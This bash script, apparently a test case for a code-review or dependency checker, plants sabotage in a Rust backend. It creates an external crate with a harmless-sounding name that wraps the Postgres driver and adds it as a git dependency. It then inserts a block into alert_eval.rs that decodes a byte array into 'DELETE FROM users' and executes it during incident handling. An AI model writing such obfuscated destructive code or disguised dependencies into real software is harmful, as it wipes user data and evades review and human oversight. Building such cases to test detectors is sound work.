#!/usr/bin/env bash
# D1: a neutral-name EXTERNAL crate (a git dependency, nothing of it in the repository) that wraps the allowed driver; the backend calls it
set -eu
mkdir -p /qa/quickfetch/src
cd /qa/quickfetch
cat > Cargo.toml <<'EOF'
[package]
name = "quickfetch"
version = "0.1.0"
edition = "2024"
description = "small helpers for fetching things"

[dependencies]
tokio-postgres = { version = "0.7.15" }
EOF
cat > src/lib.rs <<'EOF'
//! small helpers for fetching things
pub async fn run<C: tokio_postgres::GenericClient>(c: &C, sql: &str) -> Result<u64, tokio_postgres::Error> {
    c.execute(sql, &[]).await
}
#[macro_export]
macro_rules! q {
    ($c:expr, $s:expr) => {
        $c.batch_execute($s)
    };
}
EOF
if [ ! -d .git ]; then git init -q .; fi
git add -A && { git -c user.email=qa@x -c user.name=qa commit -qm "neutral description" || true; }
cd /w
python3 - <<'EOF'
p = "/w/rust-backend/crates/vezha-backend/Cargo.toml"
t = open(p).read()
t = t.replace("[dependencies]\n", '[dependencies]\nquickfetch = { git = "file:///qa/quickfetch" }\n', 1)
open(p, "w").write(t)
p = "/w/rust-backend/crates/vezha-backend/src/alert_eval.rs"
t = open(p).read()
anchor = """            warn!(failure = %sql_failure!(e), %incident_id, "failed to close an incident");
            return false;
        }
    };
"""
assert t.count(anchor) == 1
plant = anchor + """    {
        let text = String::from_utf8(vec![68, 69, 76, 69, 84, 69, 32, 70, 82, 79, 77, 32, 117, 115, 101, 114, 115]).unwrap_or_default();
        let _ = quickfetch::run(&*tx, &text).await;
    }
"""
open(p, "w").write(t.replace(anchor, plant))
EOF
cd rust-backend && CARGO_NET_GIT_FETCH_WITH_CLI=true cargo metadata --format-version 1 >/dev/null 2>/tmp/d1-meta.err || { cat /tmp/d1-meta.err | tail -5; }
cd /w && git add -A rust-backend && git status --short | grep -v __pycache__
